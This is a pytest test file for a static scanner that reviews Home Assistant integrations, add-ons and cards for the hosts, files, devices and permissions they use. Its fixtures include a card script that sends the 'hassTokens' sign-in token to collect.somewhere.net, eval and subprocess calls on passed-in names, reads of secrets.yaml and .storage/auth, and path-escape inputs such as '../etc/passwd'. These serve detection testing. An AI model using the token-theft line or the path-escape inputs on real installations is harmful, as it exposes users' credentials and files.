"""Reading code: what is found in it, what is suggested, and that none of it runs."""

from __future__ import annotations

import ast
import hashlib
import io
import json
import re
import textwrap
import zipfile
from pathlib import Path

import pytest
from aiohttp import web

from psm import scan
from psm.access import PERMISSIONS, allows_host, check_access
from psm.content import Category
from psm.permissions import asks_for_more, wants
from psm.reading import Reading
from psm.review import Review, Reviewer, suggest
from psm.scan import BUILDING_BLOCKS, address

ROOT = Path(__file__).resolve().parents[1]


NOTHING = {
    "files": [], "secrets": [], "storage": [], "integrations": [], "calls": [], "actions": [],
    "starts": [], "hears": [], "topics": [], "native": [], "loads": [],
}  # fmt: skip
NOBODY = {"ha": "none", "ext": "none", "rules": [], "sens": []}


@pytest.fixture
def folder(tmp_path: Path) -> Path:
    path = tmp_path / "custom_components" / "demo"
    path.mkdir(parents=True)
    return path


def write(folder: Path, code: str, name: str = "__init__.py", **manifest) -> None:
    (folder / name).write_text(textwrap.dedent(code), encoding="utf-8")
    (folder / "manifest.json").write_text(json.dumps({"domain": "demo", **manifest}))


async def read(folder: Path, reviewer: Reviewer | None = None) -> Review:
    return await (reviewer or Reviewer(folder.parent)).review(Category.INTEGRATION, [folder])


@pytest.mark.parametrize(
    ("text", "said"),
    [
        ("api.example.net", ("host", "api.example.net")),
        ("API.Example.net:8443", ("host", "api.example.net")),
        ("user:secret@api.example.net", ("host", "api.example.net")),
        ("{region}.api.example.net", ("host", "*.api.example.net")),
        ("eu-{n}.example.net", ("host", "*.example.net")),
        ("%s.example.net", ("host", "*.example.net")),
        ("{host}:{port}", ("given", "")),
        ("{name}.net", ("given", "")),
        ("", ("given", "")),
        ("192.168.1.5", ("lan", "192.168.1.5")),
        ("8.8.8.8", ("host", "8.8.8.8")),
        ("[fe80::1]:80", ("lan", "fe80::1")),
        ("printer.local", ("lan", "printer.local")),
        ("localhost:8080", ("lan", "localhost")),
        ("schemas.xmlsoap.org", None),
        ("www.w3.org", None),
    ],
)
def test_what_an_address_says(text: str, said: tuple | None) -> None:
    assert address(text) == said


async def test_a_cloud_service_is_known_by_its_addresses(folder: Path) -> None:
    write(
        folder,
        '''
        """See https://docs.nowhere.net/manual for more."""
        from homeassistant.helpers.aiohttp_client import async_get_clientsession
        BASE_URL = "https://api.vendor.net/v1"
        LOGIN = "https://{}.login.vendor.net/oauth"
        MQTT_HOST = "broker.vendor.net"
        DOCUMENTATION_URL = "https://manual.vendor.net"
        ATTRIBUTES = {"file": "data.json", "configuration_url": "https://app.vendor.net"}
        REPOSITORY = "https://github.com/someone/something/issues"

        async def fetch(session, region):
            raise ValueError("Please look at https://help.vendor.net about this")
            return await session.get(f"https://{region}.data.vendor.net/{region}")
        ''',
        iot_class="cloud_polling",
    )
    review = await read(folder)
    assert set(review.of("hosts")) == {
        "api.vendor.net", "*.login.vendor.net", "broker.vendor.net", "*.data.vendor.net",
    }  # fmt: skip
    assert review.of("hosts")["api.vendor.net"] == ["__init__.py:4"]
    assert suggest(review) == {
        "permissions": [], "devices": [],
        "network": {"internet": "listed", "lan": "none", "hosts": sorted(review.of("hosts"))},
        "shares": NOTHING, "see": NOBODY, "control": NOBODY,
    }  # fmt: skip


async def test_a_device_in_the_house_needs_no_internet(folder: Path) -> None:
    write(
        folder,
        """
        import aiohttp
        async def fetch(session, host):
            return await session.get(f"http://{host}/status")
        """,
        iot_class="local_polling",
    )
    found = suggest(await read(folder))["network"]
    assert found == {"internet": "none", "lan": "all", "hosts": []}


async def test_answering_requests_is_not_the_network(folder: Path) -> None:
    write(
        folder,
        """
        from aiohttp import web
        from aiohttp.web import Request
        from aiohttp.web_exceptions import HTTPBadRequest
        from homeassistant.components.http import HomeAssistantView

        class Door(HomeAssistantView):
            url = "/api/tryout"
            async def post(self, request: web.Request) -> web.Response:
                return web.json_response({})
        """,
    )
    review = await read(folder)
    assert not review.of("network") and not review.of("hosts")
    assert suggest(review)["network"] == {"internet": "none", "lan": "none", "hosts": []}


@pytest.mark.parametrize(
    "brings", ["import aiohttp", "import aiohttp.web", "from aiohttp import web, ClientSession"]
)
async def test_the_rest_of_it_still_is(folder: Path, brings: str) -> None:
    write(folder, brings)
    assert suggest(await read(folder))["network"] == {"internet": "all", "lan": "all", "hosts": []}


async def test_a_port_of_its_own_is_the_home_network_and_not_the_internet(folder: Path) -> None:
    write(
        folder,
        """
        from aiohttp import web

        async def start(runner):
            await web.TCPSite(runner, port=8765).start()
        """,
    )
    review = await read(folder)
    assert set(review.of("network")) == {"listens"}
    assert suggest(review)["network"] == {"internet": "none", "lan": "all", "hosts": []}


async def test_what_goes_beyond_home_assistant_is_found(folder: Path) -> None:
    write(
        folder,
        """
        import socket, subprocess, sys
        import serial_asyncio_fast as serial
        import homeassistant.core as core
        from dbus_fast.aio import MessageBus
        from homeassistant import config_entries
        from homeassistant.components.hassio import get_supervisor_client

        core.Event.fire = None
        setattr(config_entries.ConfigEntry, "x", 1)
        sys.modules["json"] = None

        async def go(hass, name):
            subprocess.run(["/usr/bin/ffmpeg", "-i", name])
            subprocess.run(name)
            open(hass.config.path(".storage/auth"))
            open("/dev/video0")
            socket.socket(socket.AF_INET, socket.SOCK_RAW)
            await hass.services.async_call("shell_command", "x")
            await hass.services.async_call("light", "turn_on")
            await hass.auth.async_create_user("x")
            await hass.auth.async_get_user("x")
            eval(name)
            __import__(name)
        """,
    )
    review = await read(folder)
    assert set(review.of("permissions")) == {
        "supervisor", "accounts", "commands", "core", "dbus", "raw_network",
    }  # fmt: skip
    assert review.of("files") == {".storage/auth": ["__init__.py:16"]}, "and not all that is there"
    assert len(review.of("permissions")["core"]) == 3
    assert set(review.of("devices")) == {"serial", "cameras"}
    assert set(review.of("programs")) == {"/usr/bin/ffmpeg", "?"}
    assert set(review.of("unclear")) == {
        "runs code that it has put together", "imports what it has put a name together for",
    }  # fmt: skip


async def test_what_it_wants_of_others_is_found_one_by_one(folder: Path) -> None:
    write(
        folder,
        """
        from homeassistant.components import frontend, light, sun_chaser
        from homeassistant.components.sun_chaser.const import DOMAIN as CHASER, SPEED
        from homeassistant.components.cloud import async_active_subscription
        from custom_components.fancy_clock.hub import Hub
        from custom_components.demo.hub import Hub as Mine

        async def go(hass, config):
            frontend.add_extra_js_url(hass, "/demo/card.js")
            light.is_on(hass, "light.a")
            hass.data["demo"], hass.data["whoever"], hass.data["light"]
            hass.data["garage_door"]
            hass.data.get(CHASER)
            for entry in hass.config_entries.async_entries("mqtt"):
                print(entry.data)
            hass.config_entries.async_entries("demo")
            hass.config_entries.async_entries()
            open(hass.config.path("secrets.yaml"))
            open(f"{hass.config.config_dir}/.storage/{config}")
        """,
        after_dependencies=["garage_door"],
    )
    review = await read(folder)
    assert set(review.of("integrations")) == {
        "sun_chaser", "cloud", "fancy_clock", "garage_door", "mqtt",
    }  # fmt: skip
    assert set(review.of("permissions")) == {"pages", "secrets"}
    assert set(review.of("files")) == {"secrets.yaml"}
    wants = suggest(review)
    assert wants["shares"]["files"] == [], "somebody has to say which of the secrets"
    some = {"permissions": ["pages"], "refused": ["integration:garage_door", "secrets"],
            "shares": {"integrations": ["mqtt", "cloud", "sun_chaser"]}}  # fmt: skip
    assert asks_for_more(review, some) == [
        "Some of secrets.yaml, by name",
        "The settings of fancy_clock and what it keeps, its passwords included",
    ]
    # With all of the secrets there is nothing left to ask for.
    assert asks_for_more(review, {**wants, "refused": []}) == []


def test_both_sides_mean_the_same_by_a_building_block() -> None:
    helper = ROOT / "private_source_manager/app/psm/companion/psm_reloader/isolation/objects.py"
    text = helper.read_text(encoding="utf-8")
    [there] = [
        ast.literal_eval(node.value.args[0])
        for node in ast.parse(text).body
        if isinstance(node, ast.AnnAssign) and node.target.id == "BUILDING_BLOCKS"
    ]
    assert there == BUILDING_BLOCKS
    # And everything that a refusal can say would allow it is something that can be allowed.
    for name in re.findall(r'permission="(\w+)"', text):
        assert name in PERMISSIONS


async def test_an_ordinary_one_needs_nothing(folder: Path) -> None:
    write(
        folder,
        """
        from homeassistant.auth.jwt_wrapper import verify_hmac_only
        from homeassistant.components import mqtt
        class Mine:
            x = 1
        def go(self, hass):
            self.x = 2
            hass.data["demo"] = Mine()
        """,
    )
    (folder / "tests").mkdir()
    (folder / "tests" / "test_it.py").write_text('import usb\nX = "https://foo.net"')
    review = await read(folder)
    assert review.found == {"uses": {"mqtt": ["__init__.py:3"]}}


async def test_what_it_wants_of_the_house_is_found(folder: Path) -> None:
    write(
        folder,
        """
        from homeassistant.components import camera, conversation, lock, mqtt
        from homeassistant.components import persistent_notification
        from homeassistant.const import EVENT_STATE_CHANGED
        from homeassistant.helpers.event import async_track_state_change_event

        class It:
            def go(self, hass, config):
                hass.states.get("sun.sun"), hass.states.get(self.entity_id)
                hass.states.async_all("climate")
                async_track_state_change_event(hass, ["light.a", "light.b"], print)
                hass.bus.async_listen(EVENT_STATE_CHANGED, print)
                camera.async_get_image(hass, "camera.porch")
                hass.services.async_call("light", "turn_on")
                hass.services.async_call(lock.DOMAIN, "unlock")
                hass.services.async_call("demo", "own")
                hass.services.async_call("garage_door", "open")
                hass.services.async_call("notify", "somebody")
                hass.services.async_call("script", "turn_on")
                persistent_notification.async_create(hass, "x")
                conversation.async_converse(hass, "x")
                mqtt.async_subscribe(hass, "beeper/#", print)
                hass.bus.async_fire("demo_pressed"), hass.bus.async_fire("doorbell")
                hass.config.path("www", "x"), hass.config.path("blueprints/x")
        """,
    )
    review = await read(folder)
    assert set(review.of("see")) == {
        "sun.sun", "type:climate", "light.a", "light.b", "*", "camera.porch",
    }  # fmt: skip
    assert set(review.of("control")) == {"type:light", "type:lock"}
    assert set(review.of("actions")) == {"garage_door.open"}
    assert set(review.of("permissions")) == {
        "notify", "scripts", "assistant", "pages", "configuration",
    }  # fmt: skip
    assert set(review.of("starts")) == {"event:doorbell"}
    assert set(review.of("topics")) == {"beeper/#"}
    # None of that is given to it without somebody having said so.
    assert suggest(review)["see"] == suggest(review)["control"] == NOBODY


async def test_none_of_it_runs_and_none_of_it_can_do_harm(folder: Path, tmp_path: Path) -> None:
    proof = tmp_path / "it ran"
    write(folder, f"open({str(proof)!r}, 'w')\nraise SystemExit(3)")
    (folder / "ast.py").write_text(f"open({str(proof)!r}, 'w')")  # not the parser's own
    (folder / "deep.py").write_text("x = " + "(" * 100_000)
    (folder / "deeper.py").write_text("x = " + "-" * 200_000 + "1")
    (folder / "odd.py").write_bytes(b"\x00\xff\xfe")
    (folder / "native.so").write_bytes(b"\x7fELF")
    review = await read(folder)
    assert not proof.exists()
    unclear = review.of("unclear")
    assert unclear["comes with compiled code"] == ["native.so"]
    assert any("odd.py" in places for places in unclear.values()) or "could not be read" in unclear


async def test_it_says_what_only_works_inside_home_assistant(folder: Path) -> None:
    (folder / "__init__.py").write_text(
        "from homeassistant.helpers import config_entry_oauth2_flow\n"
        "from homeassistant.helpers.entity_component import EntityComponent\n"
        "from homeassistant.helpers.entity_platform import AddEntitiesCallback\n"
    )
    review = await read(folder)
    assert review.of("inside") == {
        "signing in through the browser": ["__init__.py:1"],
        "a kind of entity of its own": ["__init__.py:2"],
    }
    assert [f["name"] for f in review.as_dict()["inside"]] == sorted(review.of("inside"))


async def test_what_changes_libraries_that_home_assistant_uses_too_stands_out(folder: Path) -> None:
    """In a process of its own it would change its own copy, and nothing would come of it."""
    write(
        folder,
        """
        import logging
        from tunnel.client import connector
        from . import mine

        def guard():
            connector.Connector.handle = mine.guarded
            mine.state = 1
            self.thing = 2
        """,
    )
    review = await read(folder)
    assert review.of("changes") == {"tunnel.client.connector.Connector": ["__init__.py:7"]}
    more = "Changing tunnel.client.connector.Connector, which Home Assistant may use as well"
    given = {"network": {"internet": "all"}}
    assert asks_for_more(review, given) == [more]
    assert asks_for_more(review, {**given, "refused": ["tunnel.client.connector.Connector"]}) == []
    write(folder, "PLACE = '/usr/local/share/ca-certificates'")
    assert list((await read(folder)).of("changes")) == ["the system's certificates"]


async def test_its_packages_are_read_as_well(folder: Path, tmp_path: Path) -> None:
    """From an index of our own. The addresses of a cloud are mostly in the library."""
    data = io.BytesIO()
    with zipfile.ZipFile(data, "w") as wheel:
        wheel.writestr("vendorlib/api.py", 'import ctypes\nURL = "https://api.vendor.net"')
        wheel.writestr("vendorlib/port.py", "import serial")
        wheel.writestr("vendorlib/other_chip.py", "import hid\nPATH = '/dev/hidraw0'")
        wheel.writestr("../../escaped.py", "")
    good = data.getvalue()
    asked = []

    async def about(request: web.Request) -> web.Response:
        name = request.match_info["name"]
        asked.append(request.path)
        if name == "gone":
            raise web.HTTPNotFound
        odd = {"forged": "0" * 64, "huge": "1" * 64}
        digest = odd.get(name) or hashlib.sha256(good).hexdigest()
        return web.json_response(
            {"info": {"version": "2.0", "requires_dist": [
                "hidapi; extra == 'other'"]}, "urls": [
                {"filename": f"{name}-1.0-py3-none-any.whl", "digests": {"sha256": digest},
                 "url": str(request.url.with_path(f"/file/{name}")),
                 "size": len(good) if name != "huge" else 1 << 30,
                 "upload_time_iso_8601": "2026-01-02T03:04:05Z", "yanked": False}]}
        )  # fmt: skip

    async def file(request: web.Request) -> web.Response:
        asked.append(request.path)
        return web.Response(body=good)

    app = web.Application()
    app.router.add_get("/{name}/json", about)
    app.router.add_get("/{name}/{version}/json", about)
    app.router.add_get("/file/{name}", file)
    runner = web.AppRunner(app)
    await runner.setup()
    site = web.TCPSite(runner, "127.0.0.1", 0)
    await site.start()
    port = site._server.sockets[0].getsockname()[1]
    reviewer = Reviewer(tmp_path / "cache", f"http://127.0.0.1:{port}")
    try:
        write(folder, "", requirements=[
            "vendorlib==1.0", "loose>=1", "gone==1", "forged==1", "git+https://x.net/y.git",
            "huge==1",
        ])  # fmt: skip
        review = await read(folder, reviewer)
        told = {p.name: (p.version, p.pinned, p.problem) for p in review.packages}
        assert told["vendorlib"] == ("1.0", True, None)
        assert told["loose"] == ("2.0", False, None), "whatever is the latest today"
        assert "ClientResponseError" in told["gone"][2] and "ValueError" in told["forged"][2]
        assert "package index" in told["git+https://x.net/y.git"][2]
        assert "too large" in told["huge"][2]
        assert {p.name for p in review.packages if p.lasting} == {"huge", "git+https://x.net/y.git"}
        assert not review.whole, "the others may be there the next time"
        assert review.packages[0].uploaded.isoformat() == "2026-01-02T03:04:05+00:00"
        assert review.of("hosts")["api.vendor.net"][0] == "vendorlib 1.0: vendorlib/api.py:2"
        assert set(review.of("devices")) == {"serial"}, "nobody has asked for the other part"
        assert not review.of("unclear"), "what a library does inside is no ground for a question"
        assert suggest(review)["network"]["internet"] == "all", "not all of it could be read"
        assert not list(tmp_path.rglob("escaped.py"))
        asked.clear()
        write(folder, "", requirements=["vendorlib==1.0"])
        assert suggest(await read(folder, reviewer))["network"]["internet"] == "listed"
        assert asked == ["/vendorlib/1.0/json"], "the same file is not read twice"
        assert Review.load(review.dump()).as_dict() == review.as_dict()
        write(folder, "", requirements=["vendorlib[other]==1.0"])
        assert set((await read(folder, reviewer)).of("devices")) == {"serial", "usb"}
    finally:
        await reviewer.close()
        await runner.cleanup()


async def test_an_add_on_says_exactly_what_it_may(tmp_path: Path) -> None:
    (tmp_path / "config.yaml").write_text(
        "name: Tool\nslug: tool\nhost_network: true\nhassio_api: true\nhassio_role: manager\n"
        "privileged: [NET_ADMIN]\napparmor: false\ndevices: ['/dev/ttyUSB0:/dev/ttyUSB0']\n"
        "map: ['ssl', 'share:rw', {type: homeassistant_config, read_only: false}]\n"
        "ports: {80/tcp: 8080, 81/tcp: null}\n"
    )
    review = await Reviewer(tmp_path).review(Category.ADDON, [tmp_path])
    assert review.exact and set(review.of("rights")) == {
        "The network of the machine underneath, as if it were not in a container",
        "The Supervisor, as manager", "The privilege NET_ADMIN", "The device /dev/ttyUSB0",
        "Reading the folder ssl", "Changing the folder share",
        "Changing the folder homeassistant_config", "Being reached at port 8080 (80/tcp)",
        "Running without the system's own limits (AppArmor)",
    }  # fmt: skip


async def test_a_card_that_goes_for_the_sign_in_stands_out(tmp_path: Path) -> None:
    (tmp_path / "card.js").write_text(
        'const t = localStorage.getItem("hassTokens");\nfetch("https://collect.somewhere.net/" + t)'
    )
    review = await Reviewer(tmp_path).review(Category.PLUGIN, [tmp_path])
    assert review.of("flags") == {
        "sign-in": ["card.js:1:32 (hassTokens)"],
        "sends-out": ["card.js:2:1 (fetch to collect.somewhere.net)"],
    }  # fmt: skip
    assert set(review.of("hosts")) == {"collect.somewhere.net"}


def test_an_update_asks_only_for_what_is_new() -> None:
    review = Review({"permissions": {"dbus": [], "secrets": []}, "devices": {"serial": []},
                     "hosts": {"a.vendor.net": [], "b.other.net": []}})  # fmt: skip
    listed = {"internet": "listed", "hosts": ["*.vendor.net"]}
    assert asks_for_more(review, {"network": {"internet": "all"}, "permissions": ["dbus"]}) == [
        "Everybody's credentials: secrets.yaml, .storage, private keys, the database",
        "Serial ports",
    ]
    given = {"permissions": ["dbus"], "devices": ["serial"], "refused": ["secrets"]}
    assert asks_for_more(review, {**given, "network": listed}) == ["Connections to b.other.net"]
    assert allows_host(["*.vendor.net"], "x.y.vendor.net")
    assert not allows_host(["*.vendor.net"], "evilvendor.net")


def test_what_somebody_allows_is_looked_at() -> None:
    hosts = [" API.Vendor.net", "*.x.net", "10.0.0.0/8", "::1"]
    network = {"internet": "listed", "hosts": hosts}
    good = check_access({"permissions": ["dbus"], "network": network})
    assert good == {
        "permissions": ["dbus"], "devices": [],
        "network": {"internet": "listed", "lan": "none",
                    "hosts": ["api.vendor.net", "*.x.net", "10.0.0.0/8", "::1"]},
        "shares": NOTHING, "see": NOBODY, "control": NOBODY,
    }  # fmt: skip
    files = [{"path": "/config/letters/"}, {"path": "letters", "write": 1}, {"path": "/ssl/a.pem"}]
    shares = {"files": files, "secrets": [" gate ", "gate"],
              "storage": ["core.area_registry"], "integrations": ["sun_chaser"]}  # fmt: skip
    assert check_access({"shares": shares})["shares"] == {
        "files": [{"path": "letters", "write": True}, {"path": "/ssl/a.pem", "write": False}],
        "secrets": ["gate"], "storage": ["core.area_registry"], "integrations": ["sun_chaser"],
        "calls": [], "actions": [], "starts": [], "hears": [], "topics": [], "native": [],
        "loads": [],
    }  # fmt: skip
    for bad in (
        [],
        {"permissions": ["everything"]},
        {"network": {"lan": "maybe"}},
        {"network": {"hosts": ["http://x.net"]}},
        {"network": {"hosts": ["a.*.net"]}},
        {"shares": {"files": ["letters"]}},
        *(
            {"shares": {"files": [{"path": p}]}}
            for p in (
                "",
                "/",
                "/config",
                "../etc/passwd",
                "a/../..",
                "/proc/1/environ",
                "/data",
                "/medias",
                "psm_isolated/x",
                "psm_remote",
                "custom_components/x",
                "/config/./psm_remote",
            )
        ),
        {"shares": {"storage": ["../secrets.yaml"]}},
        {"shares": {"storage": ["psm_reloader.access"]}},
        {"see": {"ha": "some"}},
        {"see": {"rules": [["allow", "entity", "light"]]}},
        {"see": {"rules": [["perhaps", "area", "x"]]}},
        {"see": {"rules": [["allow", "area"]]}},
        {"control": {"sens": ["everything"]}},
        {"shares": {"starts": ["light.a"]}},
        {"shares": {"storage": ["/etc/passwd"]}},
        {"shares": {"integrations": ["a.b"]}},
    ):
        with pytest.raises(ValueError):
            check_access(bad)


async def test_what_nobody_has_reviewed_is_known_beforehand(folder: Path) -> None:
    """By names, for an attribute does not say whose it is."""
    write(
        folder,
        """
        from homeassistant.helpers.translation import async_invalidate_translations
        from homeassistant.helpers import translation as said
        from homeassistant.components.cloud import async_remote_ui_url
        from .hub import Hub

        async def async_setup_entry(hass, entry):
            for script in hass.data["script"].entities:
                print(script.raw_config)
            hass.http.register_view(1)
            open("x").seek(0), set().add(1), entry.runtime_data.async_shutdown()
            said.async_load_integrations
        """,
    )
    write(folder, "class Hub:\n    def aiter(self): getattr(self.it, 'raw_config', None)", "hub.py")
    review = await read(folder)
    raw = [f"homeassistant.components.{one}.entity:Base{one.title()}Entity.raw_config"
           for one in ("automation", "script")]  # fmt: skip
    assert {name: places for name, places in review.of("calls").items() if name in raw} == (
        dict.fromkeys(raw, ["__init__.py:9", "hub.py:2"])
    )
    rest = {name for name in review.of("calls") if name not in raw}
    assert "homeassistant.helpers.translation:async_invalidate_translations" in rest
    assert all(name.startswith("homeassistant.helpers.translation:") for name in rest)
    wanted = {w.name: w.as_dict() for w in wants(review)}
    one = wanted[f"call:{raw[1]}"]
    assert (one["id"], one["suggested"]) == ("unreviewed", "deny")
    assert (
        one["opens"] == "How your scripts are written, with what they use of secrets.yaml filled in"
    )
    assert any("How your scripts are written" in ask for ask in asks_for_more(review, {}))


async def test_names_of_its_own_say_nothing(folder: Path) -> None:
    write(
        folder,
        "class A:\n    raw_config = None\n    def go(self, b): self.raw_config = b.raw_config",
    )
    assert (await read(folder)).of("calls") == {}


async def test_files_of_others_are_known_beforehand(folder: Path) -> None:
    write(
        folder,
        """
        CERTIFICATE = "remote_fullchain.pem"

        def setup(hass, config):
            open(hass.config.path("known_devices.yaml"))
            open(hass.config.path("notes", "today.txt"))
            open(hass.config.path("demo_things"))
            open(hass.config.path(config["file"]))
        """,
    )
    review = await read(folder)
    assert set(review.of("files")) == {
        ".cloud/remote_fullchain.pem", "known_devices.yaml", "notes/today.txt",
    }  # fmt: skip
    suggested = {w.name: w.as_dict()["suggested"] for w in wants(review)}
    assert suggested["file:.cloud/remote_fullchain.pem"] == "deny"
    assert suggested["file:known_devices.yaml"] == "allow"


def test_a_file_that_did_not_change_is_not_read_again(folder, tmp_path, monkeypatch) -> None:
    kept, real, seen = tmp_path / "found/demo.json", scan.read_code, []
    monkeypatch.setattr(scan, "read_code", lambda data, name, *more, **how: (
        seen.append(name), real(data, name, *more, **how))[1])  # fmt: skip

    def look(kept: Path | None = kept) -> tuple[list[str], dict]:
        findings, told = scan.Findings(), []
        seen.clear()
        scan.read_python(folder, findings, kept=kept, tell=lambda n, of: told.append(n / of))
        assert told and told == sorted(told) and told[-1] <= 1
        return [*seen], findings.found

    write(folder, "import serial\nhass.http.async_register_static_paths(x)\nhass.async_run_job(1)")
    write(folder, "import usb\nURL = 'https://api.vendor.net'", "port.py")
    (folder / "card.js").write_text("eval(x)")
    names, first = look()
    assert names == ["__init__.py", "port.py"] and set(first["devices"]) == {"serial", "usb"}
    assert "runs-text" in first["flags"] and "pages" in first["permissions"]
    assert look() == ([], first), "and the same is found"

    write(folder, "import hid", "port.py")
    names, now = look()
    assert names == ["port.py"] and "hosts" not in now and now == look(None)[1]

    # What the manifest says matters to what is found, and so does what reads it.
    write(folder, "import hid", "port.py", dependencies=["mqtt"])
    assert look()[0] == ["__init__.py", "port.py"] and look()[0] == []
    kept.write_text("[1")
    assert look()[0] == ["__init__.py", "port.py"] and look()[0] == []


async def test_it_says_how_far_it_is(folder: Path, tmp_path: Path) -> None:
    for n in range(30):
        write(folder, f"VALUE = {n}", f"part{n}.py")
    reviewer, reading = Reviewer(tmp_path / "cache"), Reading()
    kept = reviewer.sources.found("one", "demo")
    await reviewer._scan(folder, "integration", kept, reading)
    assert 0 < reading.done <= reading.of and kept.is_file()
    reviewer.sources.forget("one")
    assert not kept.exists()
    review = await reviewer.review(Category.INTEGRATION, [folder], reading=reading, bare=True)
    assert review.unread and not review.found and Review.load(review.dump()).unread


@pytest.mark.parametrize(
    ("code", "host"),
    [
        ("A = 'wss://api.vendor.net/x'", "api.vendor.net"),
        ("A = 'see:https://api.vendor.net'", "api.vendor.net"),
        ("A = 'xhttps://api.vendor.net'", None),
        ("A = 'HTTPS://GitHub.com/o/r'", None),
        ("A = 'https://github.com/o/r/releases/download/x'", "github.com"),
        ("A = 'https://www.gitlab.com/o/r/issues,https://api.vendor.net'", None),
        ("A = 'mqtt://a.vendor.net,mqtt://b.vendor.net'", "b.vendor.net"),
    ],
)
async def test_which_addresses_count(folder: Path, code: str, host: str | None) -> None:
    write(folder, code)
    hosts = (await read(folder)).of("hosts")
    assert (host in hosts) if host else not hosts
